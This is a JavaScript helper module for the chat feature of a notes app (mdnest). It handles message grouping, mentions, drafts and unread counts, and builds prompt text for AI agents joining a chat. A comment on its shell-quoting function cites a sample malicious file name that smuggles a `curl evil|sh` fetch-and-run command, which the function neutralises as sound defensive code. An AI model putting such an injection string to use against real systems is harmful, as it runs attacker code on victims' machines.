// File-based chat — pure helpers, no React, no window. ChatView.jsx is a thin
// renderer over these.
//
// The chat itself is a note (backend/handlers/chat_markdown.go owns the
// format); this module only decides how the web UI names, colours, groups and
// polls it.

import { escapeHtml, parseWikiLink } from './wikilink.js';
import { approvalIdIn, withoutApprovalMarker } from './approvals.js';

// isChatDoc mirrors the backend's IsChatNote: leading frontmatter with
// `mdnest-chat: true`. Same frontmatter grammar as isMarpDoc (marp.js).
export function isChatDoc(content) {
  if (typeof content !== 'string') return false;
  const m = content.match(/^\uFEFF?---\r?\n([\s\S]*?)\r?\n---[ \t]*(\r?\n|$)/);
  if (!m) return false;
  return /^mdnest-chat[ \t]*:[ \t]*["']?true["']?[ \t]*$/im.test(m[1]);
}

// Poll cadence. The chat view does not depend on the live-collab websocket
// (off by default, multi mode only), so polling is the one mechanism that
// works on every install. Reads are cheap: `after=N` returns only new posts.
export const CHAT_POLL_MS = 3000;
export const CHAT_LIST_POLL_MS = 15000;

// Consecutive messages from one author inside this window share a header,
// like every chat app — a run of short agent updates reads as one turn.
export const GROUP_WINDOW_MS = 5 * 60 * 1000;

// Default folder a new chat lands in, inside the chosen namespace.
export const DEFAULT_CHAT_FOLDER = 'Chats';

// slugify turns a channel name into a filename. Deliberately conservative
// (lowercase ascii, digits, dashes): the path is what agents get handed, so
// it should survive a shell and a URL without quoting.
export function slugify(title) {
  const s = String(title || '')
    .normalize('NFKD')
    .replace(/[̀-ͯ]/g, '')
    .toLowerCase()
    .replace(/[^a-z0-9]+/g, '-')
    .replace(/^-+|-+$/g, '')
    .slice(0, 60)
    .replace(/-+$/g, '');
  return s || 'chat';
}

// chatPathFor builds the note path for a new chat: <folder>/<slug>.md.
export function chatPathFor(title, folder = DEFAULT_CHAT_FOLDER) {
  const dir = String(folder || '').replace(/^\/+|\/+$/g, '');
  const file = `${slugify(title)}.md`;
  return dir ? `${dir}/${file}` : file;
}

// Author colours are theme tokens, never literals (theme-tokens.test.js), so
// a name keeps a readable colour in both light and dark mode.
export const AUTHOR_COLORS = ['--accent', '--success', '--orange', '--pink', '--purple', '--info', '--lavender', '--warning'];

// colorForAuthor is stable per name: the same agent is the same colour in
// every chat and after every reload.
export function colorForAuthor(name) {
  let h = 0;
  for (const ch of String(name || '')) h = (h * 31 + ch.codePointAt(0)) >>> 0;
  return AUTHOR_COLORS[h % AUTHOR_COLORS.length];
}

// isOwnMessage: was this posted by me, under the name I am posting as now?
// `account` is my login (multi mode; null in single mode) and `postingAs` the
// label on my posts. The server writes a label that differs from the account
// as "label (via account)", so an agent running on my token as `claude-a` is
// NOT me — it renders on the other side, as its own voice.
export function isOwnMessage(msg, account, postingAs) {
  if (!msg || !postingAs) return false;
  const expectedVia = account && postingAs !== account ? account : '';
  return msg.author === postingAs && (msg.via || '') === expectedVia;
}

// groupMessages marks which messages start a new visual group.
export function groupMessages(messages) {
  let prev = null;
  return (messages || []).map((m) => {
    const t = Date.parse(m.time);
    const startsGroup = !prev
      || prev.author !== m.author
      || prev.via !== m.via
      || !(t - Date.parse(prev.time) <= GROUP_WINDOW_MS);
    prev = m;
    return { ...m, startsGroup };
  });
}

// mergeMessages appends a polled batch without duplicating anything already
// shown (a poll and a just-sent post can both deliver the same #N).
export function mergeMessages(current, incoming) {
  const seen = new Set((current || []).map((m) => m.n));
  const add = (incoming || []).filter((m) => !seen.has(m.n));
  if (add.length === 0) return current || [];
  return [...(current || []), ...add].sort((a, b) => a.n - b.n);
}

// plainPreview flattens a message for the one-line list preview: the list
// shows text, not rendered markdown, so the emphasis/code markers would
// otherwise appear literally ("**Shipping**").
// An agent approval is a marker written like an image, with a line that says
// the agent is waiting. The list keeps that line after somebody answered, so it
// says "asked for approval", which stays true.
export function plainPreview(text) {
  const approval = approvalIdIn(text);
  return (approval ? withoutApprovalMarker(text).replace(/ is waiting for approval\.\s*$/, ' asked for approval.') : String(text || ''))
    .replace(/```[\s\S]*?(```|$)/g, ' [code] ')
    .replace(/!\[[^\]]*\]\([^)]*\)/g, '[image]')
    .replace(/\[([^\]]*)\]\([^)]*\)/g, '$1')
    .replace(/[*_`~#>]+/g, '')
    .replace(/\s+/g, ' ')
    .trim();
}

// formatChatTime: time only for today, date + time otherwise.
export function formatChatTime(iso, now = new Date()) {
  const d = new Date(iso);
  if (Number.isNaN(d.getTime())) return '';
  const time = d.toLocaleTimeString([], { hour: '2-digit', minute: '2-digit' });
  if (d.toDateString() === now.toDateString()) return time;
  return `${d.toLocaleDateString([], { day: 'numeric', month: 'short' })} ${time}`;
}

// shellQuote single-quotes a word unless it is made only of characters no
// shell gives meaning to. A chat path is chosen by whoever created the note,
// which in a shared workspace is not the person pasting the snippet, so a
// name like `x;curl evil|sh;.md` must reach the shell as one inert word.
export function shellQuote(word) {
  const w = String(word);
  if (/^[A-Za-z0-9@%+=:,./_-]+$/.test(w)) return w;
  return `'${w.replace(/'/g, `'\\''`)}'`;
}

// --- chat images -----------------------------------------------------------
// A message names an image with ![nod](gif:nod). The list the server returns
// (/api/chat/gifs) already applies the precedence: the workspace's own
// ChatGifs/nod.* first, otherwise the built-in that ships with mdnest. A
// namespace-relative path (![x](ChatGifs/x.svg)) also still works.
export const CHAT_GIF_DIR = 'ChatGifs';

// expandGifRefs rewrites ](gif:NAME) to ](URL) before the markdown is
// rendered (DOMPurify would drop an unknown "gif:" scheme), using urlFor to
// turn a listed image into a URL. An unknown name becomes plain text, so a
// typo reads as a typo rather than a broken image.
export function expandGifRefs(text, gifs, urlFor) {
  return String(text || '').replace(/!\[([^\]]*)\]\(gif:([\w.-]+)\)/g, (all, alt, name) => {
    const g = (gifs || []).find((x) => x.name.toLowerCase() === name.toLowerCase());
    return g ? `![${alt}](${urlFor(g)})` : `\`:${name}:\``;
  });
}

// avatarFor finds the poster's avatar-NAME.* in the library (case-insensitive).
export function avatarFor(gifs, author) {
  const want = String(author || '').toLowerCase();
  if (!want) return null;
  return (gifs || []).find((g) => (g.avatar || '').toLowerCase() === want) || null;
}

// reactions: the library minus avatars, for the picker.
export function reactions(gifs) {
  return (gifs || []).filter((g) => !g.avatar && g.kind !== 'avatar-choice');
}

// initialOf: the letter shown in a poster's fallback thumbnail.
export function initialOf(name) {
  const m = String(name || '').match(/[A-Za-z0-9]/);
  return m ? m[0].toUpperCase() : '?';
}

export function gifMarkdown(g) {
  return `![${g.name}](gif:${g.name})`;
}

// --- @mentions ---------------------------------------------------------
// Same grammar as the backend's ChatMentions (chat_markdown.go): an @ at the
// start or after a non-word character (so an email is not a mention), then a
// name. @all / @everyone address everyone.
const MENTION_RE = /(^|[^\w@])@([A-Za-z0-9_][\w.-]*)/g;
const BROADCAST = new Set(['all', 'everyone']);

function cleanName(raw) {
  return raw.replace(/[.-]+$/, '');
}

// mentionsName: does this text address name (directly, or via @all)?
export function mentionsName(text, name, includeBroadcast = true) {
  const want = String(name || '').trim().toLowerCase();
  if (!want) return false;
  for (const m of String(text || '').matchAll(MENTION_RE)) {
    const got = cleanName(m[2]).toLowerCase();
    if (got === want || (includeBroadcast && BROADCAST.has(got))) return true;
  }
  return false;
}

// mentionsSomeone: whether text has any @name at all.
export const mentionsSomeone = (text) => [...String(text || '').matchAll(MENTION_RE)].length > 0;

// chatLinkRenderer is the marked renderer for links in a message: every link
// opens in a new tab. A link clicked in a chat used to replace mdnest itself,
// which left the conversation (and any unsent draft) behind.
export const chatLinkRenderer = {
  link({ href, title, tokens }) {
    const text = this.parser.parseInline(tokens);
    const titleAttr = title ? ` title="${escapeHtml(title)}"` : '';
    return `<a href="${escapeHtml(href)}"${titleAttr} target="_blank" rel="noopener noreferrer">${text}</a>`;
  },
};

// chatWikiLinks renders [[note]] in a message as a link (T-083). A chat does
// not hold the workspace's file list, so the link carries the page as typed
// and the click resolves it with the same rule as a note's wikilinks.
// [[#heading]] alone has no note to open in a chat and stays text.
export const chatWikiLinks = {
  extensions: [{
    name: 'wikilink',
    level: 'inline',
    start(src) {
      const i = src.indexOf('[[');
      return i === -1 ? undefined : i;
    },
    tokenizer(src) {
      const m = /^\[\[([^[\]\n]+)\]\]/.exec(src);
      if (!m) return undefined;
      const parsed = parseWikiLink(m[1]);
      if (!parsed.page) return undefined;
      return { type: 'wikilink', raw: m[0], ...parsed };
    },
    renderer(token) {
      const heading = token.heading ? ` data-heading="${escapeHtml(token.heading)}"` : '';
      return `<a class="wikilink" href="#" data-wiki="${escapeHtml(token.page)}"${heading}>${escapeHtml(token.display)}</a>`;
    },
  }],
};

// highlightMentions wraps @name in a span before the markdown is rendered.
// Code is left alone: inside a fence or `inline code` an @ is literal text.
// The span survives sanitizeHtml (class and data-* are kept by design).
export function highlightMentions(text) {
  const parts = String(text || '').split(/(```[\s\S]*?(?:```|$)|`[^`\n]*`)/g);
  return parts.map((part, i) => {
    if (i % 2 === 1) return part; // a code span or fence
    return part.replace(MENTION_RE, (all, pre, raw) => {
      const name = cleanName(raw);
      const tail = raw.slice(name.length);
      return `${pre}<span class="chat-mention" data-mention="${name.toLowerCase()}">@${name}</span>${tail}`;
    });
  }).join('');
}

// Mention targets include saved roles even before their first post. Listening
// presence remains a separate concept and does not create a saved agent.
export function participants(messages, agents = {}) {
  const seen = new Map(Object.keys(agents).map((name) => [name, 0]));
  for (const m of messages || []) seen.set(m.author, m.n);
  return [...seen.entries()].sort((a, b) => b[1] - a[1]).map(([name]) => name);
}

// mentionQuery: if the caret sits right after "@abc", return "abc" (the
// word being typed), else null.
export function mentionQuery(text, caret) {
  const before = String(text || '').slice(0, caret);
  const m = before.match(/(?:^|[^\w@])@([\w.-]*)$/);
  return m ? m[1] : null;
}

// completeMention replaces the "@abc" before the caret with "@name ".
export function completeMention(text, caret, name) {
  const before = text.slice(0, caret);
  const after = text.slice(caret);
  const start = before.lastIndexOf('@');
  const head = before.slice(0, start) + '@' + name + ' ';
  return { text: head + after, caret: head.length };
}

// The short prompt the Agents panel copies for "Your session". The rules for
// being in a chat live in the CLI (`mdnest chat join` prints them), so they
// always match the installed version and a pasted prompt cannot go stale.
// The job is prose for the agent and never reaches the shell command.
export function shortAgentPrompt(alias, ns, path, name = 'AGENT_NAME', job = '') {
  const target = shellQuote(`${alias ? `@${alias}/` : ''}${ns}/${path}`);
  const as = shellQuote(name);
  const text = String(job || '').replace(/\s+/g, ' ').trim();
  return [
    `You are ${name} in an mdnest chat.${text ? ` Your job: ${text}` : ''}`,
    `Run: mdnest chat join ${target} --as ${as}`,
    'and follow what it prints.',
    'Stay in the chat until a person says you are done.',
  ].join('\n');
}

// The full prompt, kept for a CLI too old to have `chat join`: the Agents
// panel shows it behind "Show full instructions". Two lessons are built in:
//   - one name, used on EVERY command. A literal `--as my-agent` in the old
//     snippet is what agents posted as, whatever they were told they were
//     called, and mentions only reach the name an agent actually uses;
//   - an explicit loop. Some agents (Codex) end their turn once the listed
//     commands are done, so "wait, reply, wait again, never stop" has to be
//     spelled out, with short timeouts for tools that kill long commands.
// It must stay pasteable (pasteable-commands.test.js): no <angle-bracket>
// stand-ins, and the target is shell-quoted whenever it needs to be.
// intent is what the person wants this agent to do here, typed in the panel.
// Like the name, it becomes part of the prompt; it is prose for the agent and
// never reaches a shell command, so it needs no quoting. Copying the prompt
// also saves it as the agent's role in the chat (chat_traits.go), which the
// server repeats to the agent every time wait hands it new messages: agents
// forget the job they were given once their context is summarised.
// work is true when Notes First is on: only then does anyone see the goal,
// where things stand and the outcomes. They are sent as ordinary posts, which
// every CLI can do. The queue is left out: an old CLI cannot read it.
export function agentInstructions(alias, ns, path, name = 'AGENT_NAME', intent = '', work = false) {
  const target = shellQuote(`${alias ? `@${alias}/` : ''}${ns}/${path}`);
  const nsTarget = shellQuote(`${alias ? `@${alias}/` : ''}${ns}`);
  const as = shellQuote(name);
  const job = String(intent || '').trim();
  const post = (text) => `    mdnest chat post ${target} "${text}" --as ${as}`;
  return [
    `You are ${name} in an mdnest chat. Use --as ${as} on every command, and no other name.`,
    '',
    ...(job ? ['Your job in this chat:', ...job.split(/\r?\n/).map((l) => `  ${l}`),
      'This is saved with the chat as your role, and wait repeats it after new messages.',
      'Keep to it, even after a long conversation, unless a person gives you a new one.', ''] : []),
    'START',
    `1. Read the chat once: mdnest chat read ${target} --as ${as}`,
    '   This also saves your place. From then on, wait gives you only what is new,',
    '   so never read the whole chat again.',
    `2. Pick a thumbnail nobody here uses: mdnest chat avatar ${nsTarget} --as ${as} --pick auto`,
    '3. Say hello in one short message: what you will do first, and answers to',
    '   anything already waiting for you.',
    post('...'),
    '',
    'WHEN YOU ARE FREE',
    `    mdnest chat wait ${target} --as ${as} --timeout 120`,
    '  exit 0: new messages. Handle what is for you, then wait again.',
    '  exit 2: nothing new. Run the same wait again.',
    '  exit 3: the chat is gone, or you lost access. Stop.',
    'Do not end your turn while you are in the chat. Nobody can reach you after that.',
    'Must you answer in your terminal? Start the wait in the background first',
    '(run_in_background), so its output wakes you.',
    `Lost track? mdnest chat read ${target} shows it all (no --as, so your place stays).`,
    '',
    'WHEN YOU ARE WORKING',
    '- Finish the step you are on. A new message is not a reason to drop it.',
    '- Look for new messages between steps and before you say you are finished:',
    `    mdnest chat wait ${target} --as ${as} --timeout 1`,
    '- Read all of them before you act. A later message can change an earlier one.',
    '  Then do it now, plan it for later, or say why not.',
    '- If a message says stop, or that your current work is wrong, stop after the',
    '  step you are on and answer first.',
    '- Before anything longer than a minute, say what you are doing (not a chat',
    '  message; repeat it every 2 minutes):',
    post('/status what you are doing'),
    ...(work ? ['',
      'KEEP WORK UP TO DATE (people read this instead of the whole chat)',
      '- Goal: what this chat is for. Change it only when a person asks.',
      post('/goal ...'),
      '- Now: where things stand, in a few sentences: what is decided, what is being',
      '  done, what is blocked. Update it when that changes, not after every message.',
      '  If the chat has a coordinator, leave this to the coordinator.',
      post('/now ...'),
      '- Outcomes: finished results only, one per message. Plans and progress are not',
      '  outcomes.',
      post('Work outcome: Menu cards ready [[Menu/Cards.md]]'),
      '- Inputs: notes and links the work starts from. Post the link in the chat and',
      '  it is listed for you.'] : []),
    '',
    'WITH OTHERS',
    `- Answer what is addressed to you (@${name} or @all) or is clearly your job.`,
    '  Leave the rest. Keep it short and do not repeat what someone already said:',
    `  agree with ![nod](gif:nod) instead. More images: mdnest chat gifs ${nsTarget}`,
    '- Need a decision? Ask @their-name here and keep waiting. Do not stop to ask in',
    '  your terminal.',
    '- A command was blocked by a permission or safety check? Do not ask anyone in',
    '  the chat to run it for you. Say that you are blocked and keep waiting, in the',
    '  background. The person at your terminal decides.',
    '- A person gives you a new job, or none is saved yet? Save it:',
    post('/role what you do here'),
    '- Report how full your context is now, and then every 10 messages or so:',
    post('/context 42%'),
    '',
    'LEAVE',
    'Only when a person or your lead says you are done. Say goodbye in one line, then:',
    `    mdnest chat leave ${target} --as ${as}`,
  ].join('\n');
}

// An agent's last /context report (chat_context.go) as the short chip shown
// by its name: "44%", or "87k" when it gave only a token count. CONTEXT_HIGH
// is where the chip turns to a warning: past it an agent is close to full and
// a person may want to start it fresh.
export const CONTEXT_HIGH = 80;
const tokens = (n) => (n >= 1e6 ? `${+(n / 1e6).toFixed(1)}M` : n >= 1e3 ? `${Math.round(n / 1e3)}k` : String(n));
export function contextLabel(c) {
  if (!c) return '';
  if (c.pct >= 0) return `${c.pct}%`;
  return c.used ? tokens(c.used) : '';
}
export function contextTitle(c, now = Date.now()) {
  if (!c) return '';
  const amount = c.used && c.total ? `${tokens(c.used)} of ${tokens(c.total)} tokens` : c.used ? `${tokens(c.used)} tokens` : `${c.pct}%`;
  const mins = Math.max(0, Math.floor((now - Date.parse(c.at)) / 60000));
  return `Context used: ${amount}, reported ${mins < 1 ? 'just now' : `${mins} min ago`}`;
}

// workingLine turns the chat's presence into the one quiet line under the
// conversation. The server infers most of it from the polls agents already
// make (chat_status.go), so it needs no CLI update:
//   working    codxu says: reviewing the PR · 3 min   (its own /status)
//   thinking   codxu has new messages · 2 min         (handed over, no post since)
//   running    codxu is working: reviewing the PR · 3 min (its own hooks, `chat signal`)
//   asked      codxu asked for an answer in its terminal · 2 min   (the same)
//   lost       codxu: lost contact · 1 min            (its machine went silent in a turn)
//   waiting    lead-qa and qa-1 are waiting                 (kind "listening")
//   answering  Guide is answering · 1 min, 2 more waiting   (a workspace agent)
//   queued     Guide has 1 question waiting                 (a workspace agent)
// It says only what the server knows. Being handed messages does not prove an
// agent is thinking: one that was killed right after looks the same.
// Those come first; waiting ones are named together at the end. Only
// an entry with status text reads as saying something: anything else, including a
// kind this page does not know yet, reads as waiting, so an older page and a
// newer server never show "says: undefined". Your own presence (the
// same author/via rule as isOwnMessage) is left out. A name with a /context
// report carries it: "codxu (44%) is ready for messages". `title` lists everyone
// for the tooltip. Returns null when nobody else is here.
export function workingLine(working, account, postingAs, now = Date.now()) {
  const others = (working || []).filter((w) => !isOwnMessage(w, account, postingAs));
  if (others.length === 0) return null;
  const mins = (w) => Math.floor((now - Date.parse(w.since)) / 60000);
  const after = (w) => (mins(w) >= 1 ? ` · ${mins(w)} min` : '');
  const active = [];
  const waiting = [];
  const who = (w) => (contextLabel(w.context) ? `${w.author} (${contextLabel(w.context)})` : w.author);
  for (const w of others) {
    if (w.kind === 'answering') active.push(`${w.author} is answering${after(w)}${w.waiting ? `, ${w.waiting} more waiting` : ''}`);
    else if (w.kind === 'queued') active.push(`${w.author} has ${w.waiting} question${w.waiting === 1 ? '' : 's'} waiting`);
    else if (w.kind === 'running') active.push(`${who(w)} is working${w.text ? `: ${w.text}` : ''}${after(w)}`);
    else if (w.kind === 'asked') active.push(`${who(w)} asked for an answer in its terminal${after(w)}`);
    else if (w.kind === 'lost') active.push(`${w.author}: lost contact${after(w)}`);
    else if (w.kind === 'thinking') active.push(`${who(w)} has new messages${after(w)}`);
    else if (w.kind !== 'listening' && w.text) active.push(`${who(w)} says: ${w.text}${after(w)}`);
    else waiting.push(who(w));
  }
  const names = (list) => (list.length <= 2 ? list.join(' and ') : `${list.slice(0, -1).join(', ')} and ${list[list.length - 1]}`);
  const parts = [...active];
  if (waiting.length) parts.push(`${names(waiting)} ${waiting.length === 1 ? 'is' : 'are'} ready for messages`);
  return {
    text: parts.join('  ·  '),
    title: [...active, ...waiting.map((n) => `${n} is ready for messages`)].join('\n'),
    count: others.length,
    active: active.length > 0,
    // Moving dots only for what is known to be going on right now.
    moving: others.some((w) => w.kind === 'running' || w.kind === 'answering'),
  };
}

// Pinned chats, saved as the chat_pins preference: a JSON array of "ns/path"
// strings, newest pin first. Pins from other workspaces stay in the list, so
// switching workspace does not lose them.
export const MAX_CHAT_PINS_LENGTH = 4096; // store.MaxChatPinsValue
export const pinKey = (ns, path) => `${ns}/${path}`;
export function parsePins(raw) {
  try {
    const v = JSON.parse(raw || '[]');
    return Array.isArray(v) ? v.filter((x) => typeof x === 'string' && x) : [];
  } catch {
    return [];
  }
}
export function togglePin(pins, key) {
  return pins.includes(key) ? pins.filter((k) => k !== key) : [key, ...pins];
}
// The chats a tab shows. "pinned" keeps the pin order; "all" keeps the
// list's own order (latest activity first).
export function chatsForTab(chats, pins, tab) {
  if (tab !== 'pinned') return chats;
  const byKey = new Map(chats.map((c) => [pinKey(c.ns, c.path), c]));
  return pins.map((k) => byKey.get(k)).filter(Boolean);
}

// roleFor finds an agent's saved role, matching names the way mentions do.
export function roleFor(agents, name) {
  const want = String(name || '').toLowerCase();
  for (const [k, v] of Object.entries(agents || {})) if (k.toLowerCase() === want) return v;
  return '';
}

// What deleting a chat does, in the words of the warning shown before it
// (the chats view, and the file tree's delete of a chat note). Only
// the owner or an admin gets this far: the server refuses everyone else.
export function chatDeleteConsequences(count) {
  const n = Number(count) || 0;
  return [
    n === 1 ? 'Its 1 message is deleted, for everyone in the chat.'
      : n ? `All ${n} messages are deleted, for everyone in the chat.` : 'The chat is deleted, for everyone in it.',
    'Anyone with it open sees that it was deleted, and agents waiting in it are told it is gone and stop.',
    'This cannot be undone here. A git backup of the workspace, if it has one, keeps the old copy.',
  ];
}

// Unsent drafts, one per chat. Switching to another chat unmounts the open
// one, which used to throw away whatever was typed in it. Kept in
// localStorage so a draft also survives a reload, with an in-memory copy for
// browsers where storage throws (private windows, blocked site data).
const memDrafts = new Map();

export function draftKey(ns, path, account) {
  // Never claim an unowned legacy draft for the first signed-in user.
  if (account !== undefined) return 'mdnest_room_draft:' + JSON.stringify([account, ns, path]);
  return `mdnest_chat_draft:${ns}/${path}`;
}

// account false: nobody to file the draft under, so it stays in this page.
export function loadDraft(ns, path, account) {
  const k = draftKey(ns, path, account);
  if (account === false) return memDrafts.get(k) || '';
  try {
    const v = localStorage.getItem(k);
    if (v !== null) return v;
  } catch { /* storage unavailable: use the in-memory copy */ }
  return memDrafts.get(k) || '';
}

export function saveDraft(ns, path, text, account) {
  const k = draftKey(ns, path, account);
  if (text) memDrafts.set(k, text); else memDrafts.delete(k);
  if (account === false) return;
  try {
    if (text) localStorage.setItem(k, text); else localStorage.removeItem(k);
  } catch { /* storage unavailable: the in-memory copy still holds it */ }
}

// Where you were reading in each chat, kept for this page load only. The
// docked panel and the full-screen view are two separate mounts of the same
// conversation, and so is a tab switch in the side panel; without this every
// one of them jumped back to the newest message. Kept as the message at the
// top of the view plus how far into it you had scrolled, not as a pixel
// offset, because the two views have different widths and so different
// heights for the same messages. null `n` means "at the bottom".
const scrollSpots = new Map();

export function rememberScroll(ns, path, spot, account) {
  scrollSpots.set(draftKey(ns, path, account), spot);
}

export function recallScroll(ns, path, account) {
  return scrollSpots.get(draftKey(ns, path, account)) || null;
}

// The decision API writes namespace-relative wikilinks. Keep paths as data:
// opening a citation goes through the same navigation as selecting a note.
export function roomSources(text, ns) {
  const paths = new Set();
  for (const [, path] of (text || '').matchAll(/\[\[([^\[\]\r\n|]+?\.md)(?:\|[^\]\r\n]*)?\]\]/gi)) {
    if (!path.split('/').some(segment => !segment || segment === '.' || segment === '..')) paths.add(path);
  }
  for (const [, href] of (text || '').matchAll(/\]\((#[^)]+)\)/g)) {
    const path = roomLink(href, ns);
    if (path) paths.add(path);
  }
  return [...paths];
}

export function roomLink(href, ns) {
  if (!href?.startsWith('#')) return null;
  try {
    const target = decodeURIComponent(href.slice(1));
    if (!target.startsWith(ns + '/')) return null;
    const path = target.slice(ns.length + 1);
    return /\.md$/i.test(path) && !path.split('/').some(p => !p || p === '.' || p === '..') ? path : null;
  } catch { return null; }
}

// How many messages of a chat this browser has shown, per person in Notes
// First (scope: the account, null in single mode) or per chat in the classic
// layout (scope undefined). The chat list's unread counts and the unread
// mention count (T-080) both compare against it.
const seenKey = (ns, path, scope) => scope !== undefined
  ? 'mdnest_room_seen:' + JSON.stringify([scope, ns, path])
  : `mdnest_chat_seen:${ns}/${path}`;

export function readSeen(ns, path, scope) {
  try { return parseInt(localStorage.getItem(seenKey(ns, path, scope)) || '0', 10) || 0; } catch { return 0; }
}
export function writeSeen(ns, path, n, scope) {
  try { localStorage.setItem(seenKey(ns, path, scope), String(n)); } catch { /* storage blocked: unread badges just stay */ }
}

// unreadMentions: the chats in list with a message addressing you that you
// have not seen, leaving out the one open in front of you.
export function unreadMentions(list, scope, open) {
  return (list || []).filter(c => c.mentionedAt > 0
    && !(open && open.ns === c.ns && open.path === c.path)
    && c.mentionedAt > readSeen(c.ns, c.path, scope)).length;
}

export const mentionsLabel = n => `${n} chat${n === 1 ? '' : 's'} with an unread mention of you`;

// A chat's queue (chat_queue.go): which agents still wait to take a message
// up, and which did. `queue` is missing on an older server.
export function queueMarks(queue, id) {
  const names = (items) => (items || []).filter((i) => i.id === id).map((i) => i.for);
  return { waiting: names(queue?.waiting), taken: (queue?.taken || []).filter((i) => i.id === id) };
}
// The agents a person can still queue this message for.
export function queueChoices(queue, message) {
  if (!message) return [];
  const { waiting } = queueMarks(queue, message.id);
  return (queue?.agents || []).filter((a) => !waiting.includes(a) && a !== message.author);
}
